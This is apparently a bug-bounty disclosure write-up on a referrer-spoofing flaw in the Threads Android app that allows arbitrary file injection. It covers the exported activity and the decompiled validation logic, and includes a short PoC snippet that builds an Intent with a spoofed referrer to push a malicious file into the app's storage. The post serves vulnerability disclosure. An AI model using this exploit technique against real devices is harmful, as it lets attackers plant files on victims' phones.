---
title: Meta Threads(AOS) Arbitrary File Injeciton Writeup
description: >-
  This is a post describe how to trigger Arbitrary File Injection in Threads Android App
author: Cronus
date: 2026-12-21 10:17:00 +0900
categories: [Security, Bug Bounty]
tags: [1-Day]
pin: True
image:
  path: /assets/img/meta_thread_writeup/meta_thread_writeup.jpeg
  width: 300
  height: 300
---

## 1. Summary
---
Threads for Android includes `ClipsThreadShareHandlerActivity`, which receives shared media files (images and videos) and saves them to internal storage. This Activity can be invoked by external apps and uses `Activity.getReferrer()` to determine whether a request originated from Threads itself. 

However, a logic flaw allows an external app to manipulate the referrer through an Intent, making an external request appear to originate from within Threads. Because Threads applies less strict validation to files requested internally, an attacker can inject arbitrary malicious files into its internal storage. When the attack is executed, an attacker-specified malicious file is injected into the Threads Draft feature on the victim’s device.

This vulnerability falls under `CWE-290(Authentication Bypass by Spoofing)` and `CWE-940(Improper Verification of Source of a Communication Channel)`.

## 2. Information
---

| Item | Details |
|---|---|
| Product | Threads for Android (com.instagram.barcelona) |
| Vulnerable Entry Point | ClipsThreadShareHandlerActivity |
| Affected Version | App: v436.0.0.44.75(APK) / Device: Android 17(API 37, Latest Version) |
| Attacker Prerequisites | An ordinary third-party app installed on the device |
| Attacker-Controlled Values | Intent.EXTRA_REFERRER_NAME, content URI |
| Confirmed Impact | Arbitrary file writes to the app’s private internal storage |
| Classification | CWE-290. The exported Activity is a prerequisite for the attack path |

## 3. Analysis
---
### 3.1 Code Flow Summary

![Threads code flow]({{ '/assets/img/meta_thread_writeup/thread_codeflow.png' | relative_url }})

### 3.2 AndroidManifest.xml

```xml
<activity android:excludeFromRecents="true" android:exported="true" android:launchMode="singleInstance" android:name="com.instagram.share.handleractivity.ClipsThreadShareHandlerActivity" android:noHistory="true" android:taskAffinity="com.instagram.share.handleractivity.ClipsThreadShareHandlerActivity" android:theme="@style/Theme.DeepLinkSplashScreen">       <!-- #1 -->
    <meta-data android:name="enable-stage" android:value="enable-cold-pretos"/>
    <intent-filter android:label="@string/APKTOOL_RENAMED_0x7f130122">
        <action android:name="com.instagram.share.ADD_TO_REEL_THREAD"/>  
        <category android:name="android.intent.category.DEFAULT"/>
    </intent-filter>
</activity>
```
The `ClipsThreadShareHandlerActivity` declaration is marked as `#1` in AndroidManifest.xml. The Activity is configured with `exported="true"`, allowing external apps to invoke it.

### 3.3 Vulnerable Fucntion 1:  `BaseShareHandlerActivity.A00()`

```java
// com.instagram.share.handleractivity.ClipsThreadShareHandlerActivity
public final class ClipsThreadShareHandlerActivity extends BaseShareHandlerActivity {
}
```
`ClipsThreadShareHandlerActivity` extends `BaseShareHandlerActivity`.

```java
// com.instagram.share.handleractivity.BaseShareHandlerActivity
public void onCreate(Bundle savedInstanceState) throws IOException {
    int lifecycleTraceToken = AbstractC510001si.A00(-2139465065);
    C722002lo.A03(C013Z.A00).A0O(getIntent(), this instanceof NotesMusicShareHandlerActivity ? AnonymousClass0008.A04 : this instanceof ClipsThreadShareHandlerActivity ? AnonymousClass0008.A06 : AnonymousClass0008.A05);
    if (getUserSessionOrNull() != null && savedInstanceState != null) {
        savedInstanceState.getBoolean(AnonymousClass0000.A00(277));
    }
    super.onCreate(savedInstanceState);     // #2
    if (savedInstanceState == null) {
        processShareIntent();
        }
```
The onCreate() method in `BaseShareHandlerActivity` calls `A00()` on initial creation. (#2)


#### 3.3.1 File Uri Check
```java
// com.instagram.share.handleractivity.BaseShareHandlerActivity
private final void processShareIntent() throws IOException {
                ...
    if (this instanceof ClipsThreadShareHandlerActivity) {
        Bundle shareExtras = AbstractC3023010t.A0B(this);
        
        // #3
        if (shareExtras == null || (interactiveAssetUri = (Uri) shareExtras.getParcelable(AnonymousClass0126.A00(406))) == null) { // 406: interactive_asset_uri
            if (this instanceof NotesMusicShareHandlerActivity) {
                UserSession unsupportedNotesSession = getUserSessionOrNull();
                unsupportedMessageResId = C0010R.string._name_removed__res_0x7f130120;
                if (unsupportedNotesSession == null) {
                    unsupportedMessageResId = C0010R.string._name_removed__res_0x7f130090;
                }
            } else {
                unsupportedMessageResId = C0010R.string._name_removed__res_0x7f130120;
            }
            shareFailed = true;
            C368100Eyv.A01(this, "share_intent_app_not_supported", unsupportedMessageResId, 1); 
            // unsupportedMessageResId -> "You must login before you can share on Instagram"
        } else {
            ...
        }
```
At #3, the file URI is extracted from the Intent and checked for presence. If the file URI is missing, file processing is rejected.

#### 3.3.2 Check `APPLICATION_ID` and call root cause fuction

```java
// com.instagram.share.handleractivity.BaseShareHandlerActivity
else {
    Bundle contentExtras = AbstractC3023010t.A0B(this);
    Uri contentUri = (contentExtras == null || (contentUrl = contentExtras.getString("content_url")) == null || contentUrl.length() == 0) ? Uri.EMPTY : AnonymousClass0144.A04(contentUrl);
    String threadsApplicationId = getIntent().getStringExtra("com.instagram.platform.extra.APPLICATION_ID");

    // #4
    if (threadsApplicationId != null && threadsApplicationId.length() != 0 && (threadsShareSession = getUserSessionOrNull()) != null && AnonymousClass0460.areEqual(ExternalShareUtil.buildShareSourceInfo(this, C010W.A08(this), threadsShareSession).sourcePackage, "com.instagram.barcelona")) {
        String.valueOf(getIntent().getAction());
        String.valueOf(getIntent().getType());
        String.valueOf(getIntent().getPackage());
        C021S mediaUris = C021S.A00;
        final C08SK shareDestination = C08SK.A06;
        AnonymousClass0460.A0j(mediaUris);
        C04J6 shareRequest = new C04J6();
        shareRequest.mediaUris = mediaUris;
        shareRequest.interactiveAssetUri = interactiveAssetUri;
        shareRequest.applicationId = threadsApplicationId;
        shareRequest.contentUri = contentUri;
        shareRequest.shareDestination = shareDestination;
        C$StoreFenceHelper.DUMMY_VOLATILE = 0;
        if (!mediaUris.isEmpty() || shareRequest.interactiveAssetUri != null) {
            C468170KqT externalShareMediator = C468170KqT.A03;
            C468170KqT.A02 = shareRequest.applicationId;
            Uri requestContentUri = shareRequest.contentUri;
            if (requestContentUri != null) {
                requestContentUri.toString();
            }
            C650102aD sessionProvider = C650002aC.A0C;
            final AbstractC522601uk mediaImportSession = sessionProvider.A07(this);
            final String mediaImportMimeType = getIntent().getType();
            final List mediaUrisToImport = shareRequest.mediaUris;
            final Uri interactiveUriToImport = shareRequest.interactiveAssetUri;
            ExternalShareSourceInfo shareSourceInfo = ExternalShareUtil.buildShareSourceInfo(this, C010W.A08(this), sessionProvider.A07(this));
            final C296950Bi0 sharePreparationCallback = new C296950Bi0(externalShareMediator, this);
```
The condition at #4 checks that `APPLICATION_ID` is present and non-empty, then calls `buildShareSourceInfo`.

### 3.4 Vulnerable Function 2 : `BaseShareHandlerActivity.buildShareSourceInfo()`
```java
// p000X.AbstractC398100GgU
public static final ExternalShareSourceInfo buildShareSourceInfo(Activity activity, Intent intent, AbstractC3104013w session) throws IOException {
    String sourcePackage;
    Parcelable sharedStreamExtra;
    String errorMessage;
    AnonymousClass0460.A0b(session);
    String sourceApplication = intent.getStringExtra("source_application");
    if (sourceApplication == null || sourceApplication.length() == 0) {
        sourcePackage = activity.getCallingPackage();
        if (sourcePackage != null) {
            if (sourcePackage.length() == 0) {
                // #5 
                Uri referrer = activity.getReferrer(); // getReferrer() -> Check `android-app://com.instagram.barcelona`
                sourcePackage = referrer != null ? referrer.getAuthority() : null; // getAuthority() -> Check `com.instagram.barcelona`
            }
        }
        } 
```
The code at #5 is the core of the issue. When `buildShareSourceInfo()` is called, `getReferrer()` and `getAuthority()` are used to determine whether the request originated from within Threads. (Threads package name: com.instagram.barcelona)

```java
// p000X.AbstractC398100GgU
    C0Ku7 mediaMetadataParser = C0Ku7.A00;
    MediaUploadMetadata mediaUploadMetadata = mediaMetadataParser.A04(session, intent.getStringExtra("media_info"), null, true);
    if (mediaUploadMetadata == null && (sharedStreamExtra = intent.getParcelableExtra("android.intent.extra.STREAM")) != null) {
        mediaUploadMetadata = null;
        for (Uri sharedMediaUri : AnonymousClass0026.A1B(sharedStreamExtra)) {
            String videoMimeType = activity.getContentResolver().getType(sharedMediaUri);

            // #6: Check if media is video
            if (videoMimeType == null || !AnonymousClass0087.A1b(MediaStreamTrack.VIDEO_TRACK_KIND, 1, videoMimeType)) {
                String type = activity.getContentResolver().getType(sharedMediaUri);
                if (type != null && AnonymousClass0087.A1b("image", 1, type)) {
                    try {

                        // #7: Copy metadata
                        C326200Cxz mediaFileImporter = new C326200Cxz();
                        mediaFileImporter.A02(activity, sharedMediaUri, null, null);
                        String canonicalPath = mediaFileImporter.A00().getCanonicalPath();
                        if (canonicalPath != null) {
                            mediaUploadMetadata = mediaMetadataParser.A03(session, canonicalPath);
                        }
                    } catch (SecurityException e) {
                        e = e;
                        errorMessage = "SecurityException: Access denied to URI";
                        C088300Gl.A0F("ExternalShareUtil", errorMessage, e);
                    } catch (Exception e2) {
                        e = e2;
                        errorMessage = "Failed to copy URI to secure file";
                        C088300Gl.A0F("ExternalShareUtil", errorMessage, e);
                    }
                }
            } else {
                mediaUploadMetadata = mediaMetadataParser.A02(activity, sharedMediaUri, session);
            }
        }
    }
```
At #6, the type of media received by Threads is determined, and its metadata is saved at #7. Other code then copies this metadata to the app’s internal storage.

## 4. PoC App
---
```java
PocActivity.java
Uri payloadUri = Uri.parse("content://" + PocPayloadProvider.AUTHORITY + "/" + PocPayloadProvider.PAYLOAD_NAME);

Intent intent = new Intent();
intent.setAction(THREADS_SHARE_ACTION);
intent.addCategory(Intent.CATEGORY_DEFAULT);
intent.setComponent(new ComponentName(THREADS_PACKAGE, THREADS_SHARE_ACTIVITY));
intent.putExtra(INTERACTIVE_ASSET_URI_EXTRA, payloadUri);
intent.putExtra(APPLICATION_ID_EXTRA, getPackageName());
intent.setClipData(ClipData.newRawUri("poc_payload", payloadUri));
intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);

if (spoofReferrer) {
    // Spoof Referrer
    intent.putExtra(Intent.EXTRA_REFERRER_NAME, SPOOFED_REFERRER);
}
```
The code above contains the core logic for triggering the vulnerability in Threads. It sets the `File Uri`, `APPLICATION_ID`, and `Referrer` values required by the app. The attacker can supply the malicious file they want to inject, setting its extension to `mp4`.

## 5. Demo Video
---
<video controls playsinline style="max-width: 100%;">
  <source src="{{ '/assets/videos/thread_writeup/meta_threads_v436.0.0.44.75_unauthorized_file_Injection_poc.mov' | relative_url }}"
          type="video/mp4">
</video>

## 6. Personal Note
---
![Threads code flow]({{ '/assets/img/meta_thread_writeup/chat.png' | relative_url }})

Meta confirmed the issue as a vulnerability, but it was not eligible for a bounty. Btw, Understanding the mitigations and complex logic in Meta’s products remains an interesting challenge for a security researcher.

As AI becomes central to software development, finding logic bugs appears to require a deeper understanding of the overall architecture than before.